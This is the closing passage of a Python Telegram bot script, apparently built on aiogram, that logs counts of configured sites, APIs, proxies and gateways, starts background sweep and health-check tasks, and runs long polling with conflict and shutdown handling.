    log.info(f"{BOT_NAME} booting — "
             f"sites={len(_read_lines(F_SITES))} "
             f"apis={len(_read_lines(F_APIS))} "
             f"proxies={len(_read_lines(F_PROXY))} "
             f"au={len(db_au_gateways())}")
    asyncio.create_task(_sweep_loop())
    asyncio.create_task(_health_loop())
    asyncio.create_task(_health_all_apis())
    try:
        await dp.start_polling(bot, allowed_updates=dp.resolve_used_update_types(),
                               skip_updates=True)
    except TelegramConflictError:
        log.error("TelegramConflictError — another instance is polling same token. Suspend other services.")
        raise

if __name__ == "__main__":
    try:
        asyncio.run(main())
    except (KeyboardInterrupt, SystemExit):
        log.info("shutdown")